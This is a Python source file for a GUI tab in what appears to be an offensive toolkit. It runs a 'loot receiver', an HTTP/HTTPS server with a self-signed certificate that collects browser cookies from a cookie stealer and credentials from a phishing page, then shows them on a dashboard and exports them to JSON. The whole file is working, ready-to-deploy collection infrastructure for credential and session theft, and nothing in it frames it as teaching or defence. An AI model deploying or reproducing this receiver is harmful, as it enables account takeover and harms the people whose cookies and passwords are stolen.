"""Loot receiver: accepts cookie JSON and credential POSTs, live in the GUI.

Stand this up on the operator box (or a VPS). Point the cookie stealer's
exfil URL at http://<host>:<port>/cookies and the phishing landing page at
http://<host>:<port>/creds. Captured loot is held in memory and can be
exported to JSON from this tab.
"""

import json
import os
import ssl
import shutil
import tempfile
import subprocess
import threading
import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

import tkinter as tk
from tkinter import ttk, filedialog

from utils import BaseTab


def make_self_signed(dirpath: str):
    """Create a self-signed cert+key. Uses cryptography, falls back to openssl."""
    cert = os.path.join(dirpath, "cert.pem")
    key = os.path.join(dirpath, "key.pem")
    try:
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
    except ImportError:
        subprocess.run(
            ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
             "-keyout", key, "-out", cert, "-days", "365",
             "-subj", "/CN=loot.local"],
            check=True, capture_output=True)
        return cert, key

    key_obj = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "loot.local")])
    now = datetime.datetime.utcnow()
    cert_obj = (
        x509.CertificateBuilder()
        .subject_name(name).issuer_name(name)
        .public_key(key_obj.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now)
        .not_valid_after(now + datetime.timedelta(days=365))
        .add_extension(x509.SubjectAlternativeName(
            [x509.DNSName("loot.local"), x509.DNSName("localhost")]), critical=False)
        .sign(key_obj, hashes.SHA256())
    )
    with open(cert, "wb") as f:
        f.write(cert_obj.public_bytes(serialization.Encoding.PEM))
    with open(key, "wb") as f:
        f.write(key_obj.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.TraditionalOpenSSL,
            serialization.NoEncryption()))
    return cert, key


class LootServer(ThreadingHTTPServer):
    daemon_threads = True

    def __init__(self, addr, handler, tab):
        super().__init__(addr, handler)
        self.tab = tab


class Handler(BaseHTTPRequestHandler):
    def _read_body(self) -> bytes:
        n = int(self.headers.get("Content-Length", 0) or 0)
        return self.rfile.read(n)

    def _ok(self, payload: bytes = b'{"ok":true}'):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(payload)

    def do_POST(self):
        path = urlparse(self.path).path
        body = self._read_body()
        try:
            if path.startswith("/cookies"):
                data = json.loads(body.decode(errors="replace"))
                self.server.tab.add_loot("cookie", self.client_address[0], data)
            else:
                text = body.decode(errors="replace")
                try:
                    data = json.loads(text)
                    if isinstance(data, dict):
                        data = {k: (v if isinstance(v, list) else [v])
                                for k, v in data.items()}
                except json.JSONDecodeError:
                    data = parse_qs(text)
                self.server.tab.add_loot("cred", self.client_address[0], data)
            self._ok()
        except Exception as e:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(str(e).encode())

    def do_GET(self):
        path = urlparse(self.path).path
        if path == "/export":
            payload = json.dumps(self.server.tab.snapshot(), indent=2).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Disposition", "attachment; filename=loot.json")
            self.end_headers()
            self.wfile.write(payload)
        else:
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(self.server.tab.dashboard_html().encode())

    def log_message(self, *args):
        pass


class LootTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Loot Receiver",
                         "Run a receiver that collects stolen cookies and "
                         "phished credentials. Point the stealer at /cookies and "
                         "the phishing page at /creds. Loot is held in memory, "
                         "viewable in-browser, and exportable to JSON.")

        self.label("bind")
        self.host = self.entry(12)
        self.host.insert(0, "0.0.0.0")
        self.label("port")
        self.port = self.entry(7)
        self.port.insert(0, "8443")

        self.use_tls = tk.BooleanVar(value=True)
        ttk.Checkbutton(self.controls, text="TLS", variable=self.use_tls).pack(
            side="left", padx=(6, 4))

        self.button("Start Receiver", self.do_start)
        self.button("Stop", self.do_stop)
        self.button("Export Loot", self.do_export)
        self.button("Clear", self.clear)

        self.server: LootServer | None = None
        self.thread: threading.Thread | None = None
        self._certdir: str | None = None
        self._lock = threading.Lock()
        self.loot: list[dict] = []

        self.log("[loot] not running. set a port and start the receiver.")
        self.log("[loot] endpoints: POST /cookies (json) | POST /creds (form) "
                 "| GET / (dashboard) | GET /export (json)")
        self.log("[loot] TLS on by default: self-signed cert, stealer skips "
                 "verification. uncheck for plain http.")

    # -- loot store ---------------------------------------------------------
    def add_loot(self, kind: str, ip: str, data) -> None:
        entry = {
            "time": datetime.datetime.now().isoformat(timespec="seconds"),
            "kind": kind,
            "source": ip,
            "data": data,
        }
        with self._lock:
            self.loot.append(entry)
        if kind == "cookie":
            n = len(data) if isinstance(data, list) else 1
            hosts = sorted({c.get("host", "?") for c in data if isinstance(c, dict)})
            self.log(f"[cookie] {ip}: {n} cookies -> {', '.join(hosts[:6])}")
        else:
            self.log(f"[cred] {ip}: {data}")

    def snapshot(self) -> list[dict]:
        with self._lock:
            return list(self.loot)

    def dashboard_html(self) -> str:
        rows = []
        for e in self.snapshot():
            if e["kind"] == "cookie":
                data = e["data"] if isinstance(e["data"], list) else []
                cells = "<br>".join(
                    f"{c.get('host','?')} :: {c.get('name','?')}" for c in data[:40])
                rows.append(f"<tr><td>{e['time']}</td><td>cookie</td>"
                            f"<td>{e['source']}</td><td>{len(data)}</td>"
                            f"<td>{cells}</td></tr>")
            else:
                rows.append(f"<tr><td>{e['time']}</td><td>cred</td>"
                            f"<td>{e['source']}</td><td>1</td>"
                            f"<td>{json.dumps(e['data'])}</td></tr>")
        body = "".join(rows) or "<tr><td colspan=5>no loot yet</td></tr>"
        return f"""<!doctype html><meta charset=utf-8>
<title>Loot</title>
<style>body{{font-family:monospace;background:#16171a;color:#d7dae0;padding:20px}}
table{{border-collapse:collapse;width:100%}}td,th{{border:1px solid #333;
padding:6px;text-align:left;vertical-align:top;font-size:12px}}
th{{background:#24262b}}a{{color:#7aa2f7}}</style>
<h2>Loot Receiver</h2>
<p>{len(self.snapshot())} entries | <a href="/export">export json</a></p>
<table><tr><th>time</th><th>type</th><th>source</th><th>count</th><th>data</th></tr>
{body}</table>"""

    # -- server lifecycle ---------------------------------------------------
    def do_start(self):
        if self.server:
            self.log("[!] already running")
            return
        host = self.host.get().strip() or "0.0.0.0"
        try:
            port = int(self.port.get().strip())
        except ValueError:
            self.log("[!] bad port")
            return
        try:
            self.server = LootServer((host, port), Handler, self)
        except OSError as e:
            self.log(f"[!] cannot bind {host}:{port} -> {e}")
            self.server = None
            return

        scheme = "http"
        if self.use_tls.get():
            try:
                self._certdir = tempfile.mkdtemp(prefix="rtk_tls_")
                cert, key = make_self_signed(self._certdir)
                ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                ctx.load_cert_chain(cert, key)
                self.server.socket = ctx.wrap_socket(self.server.socket, server_side=True)
                scheme = "https"
            except Exception as e:
                self.server.server_close()
                self.server = None
                if self._certdir:
                    shutil.rmtree(self._certdir, ignore_errors=True)
                    self._certdir = None
                self.log(f"[!] TLS setup failed: {e}")
                return

        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        self.log(f"[+] receiver listening on {scheme}://{host}:{port}")
        self.log(f"    stealer exfil  -> {scheme}://<this-host>:{port}/cookies")
        self.log(f"    phish collector-> {scheme}://<this-host>:{port}/creds")

    def do_stop(self):
        if not self.server:
            self.log("[!] not running")
            return
        self.server.shutdown()
        self.server.server_close()
        self.server = None
        if self._certdir:
            shutil.rmtree(self._certdir, ignore_errors=True)
            self._certdir = None
        self.log("[*] receiver stopped")

    def do_export(self):
        loot = self.snapshot()
        if not loot:
            self.log("[!] no loot to export")
            return
        path = filedialog.asksaveasfilename(
            initialfile="loot.json", defaultextension=".json",
            filetypes=[("json", "*.json"), ("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            json.dump(loot, f, indent=2)
        self.log(f"[+] exported {len(loot)} entries -> {path}")
